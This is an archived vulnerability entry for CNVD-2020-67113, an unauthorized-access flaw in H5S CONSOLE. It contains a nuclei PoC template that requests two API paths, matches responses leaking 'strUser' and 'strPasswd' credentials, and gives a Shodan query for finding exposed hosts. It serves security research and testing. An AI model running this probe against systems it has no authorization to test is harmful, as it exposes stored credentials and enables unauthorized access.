---
title: 'CNVD-2020-67113: H5S CONSOLE - Unauthorized Access'
cve: ''
severity: 中危
type: ''
vendor: ''
product: H5S CONSOLE
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-67113.yaml
biupoc_url: https://poc.biu.life/ti/BW4QdCQ_J36Fggv1-0XNqRdNV1DeTT0zdSmeuYLfjzAt92rD193aOyLTXQELBSrEX3KfzzUlL894slMsDE0j1vG4Z90N3PIn-zs
references:
- https://s4e.io/tools/h5s-console-unauthorized-admin-access-cnvd-2020-67113
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-67113.yaml
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2020-67113.yaml
- https://zone.ci/aliyun/ali_nonvd/252069.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%9B%B6%E8%A7%86%E7%A7%91%E6%8A%80-H5S%E8%A7%86%E9%A2%91%E5%B9%B3%E5%8F%B0-GetUserInfo-%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E-CNVD-2020-67113.md
- https://avd.aliyun.com/detail?id=AVD-2021-898600
- https://mygit.osfipin.com/repository/461406901
- https://github.com/MzzdToT/HAC_Bored_Writing/blob/main/unauthorized/CNVD-2020-67113
---

# CNVD-2020-67113: H5S CONSOLE - Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BW4QdCQ_J36Fggv1-0XNqRdNV1DeTT0zdSmeuYLfjzAt92rD193aOyLTXQELBSrEX3KfzzUlL894slMsDE0j1vG4Z90N3PIn-zs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：H5S CONSOLE
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

H5S CONSOLE is susceptible to an unauthorized access vulnerability.

## PoC

```yaml
id: CNVD-2020-67113

info:
  name: H5S CONSOLE - Unauthorized Access
  author: ritikchaddha
  severity: medium
  description: H5S CONSOLE is susceptible to an unauthorized access vulnerability.
  reference:
    - https://vul.wangan.com/a/CNVD-2020-67113
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-425
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.title:"H5S CONSOLE"
  tags: cnvd,cnvd2020,h5s,unauth,h5sconsole,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/v1/GetSrc"
      - "{{BaseURL}}/api/v1/GetDevice"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'strUser'
          - 'strPasswd'
        condition: and

      - type: word
        part: body
        words:
          - 'H5_AUTO'
          - 'H5_DEV'
        condition: or

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207b06b5c53aab70b41fdecf376793e54395c141f539dfa6d2a6437df188aa692702210096ec8ed29ac346bf1e815b24b85684769f4aa7f31e8ab038b0f801aa62f4df53:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2020-67113-h5s-console-unauthorized-access.yaml`](../../pocs/2025/2025_cnvd-2020-67113-h5s-console-unauthorized-access.yaml)


## 参考链接

- https://s4e.io/tools/h5s-console-unauthorized-admin-access-cnvd-2020-67113
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-67113.yaml
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2020-67113.yaml
- https://zone.ci/aliyun/ali_nonvd/252069.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E9%9B%B6%E8%A7%86%E7%A7%91%E6%8A%80-H5S%E8%A7%86%E9%A2%91%E5%B9%B3%E5%8F%B0-GetUserInfo-%E4%BF%A1%E6%81%AF%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E-CNVD-2020-67113.md
- https://avd.aliyun.com/detail?id=AVD-2021-898600
- https://mygit.osfipin.com/repository/461406901
- https://github.com/MzzdToT/HAC_Bored_Writing/blob/main/unauthorized/CNVD-2020-67113
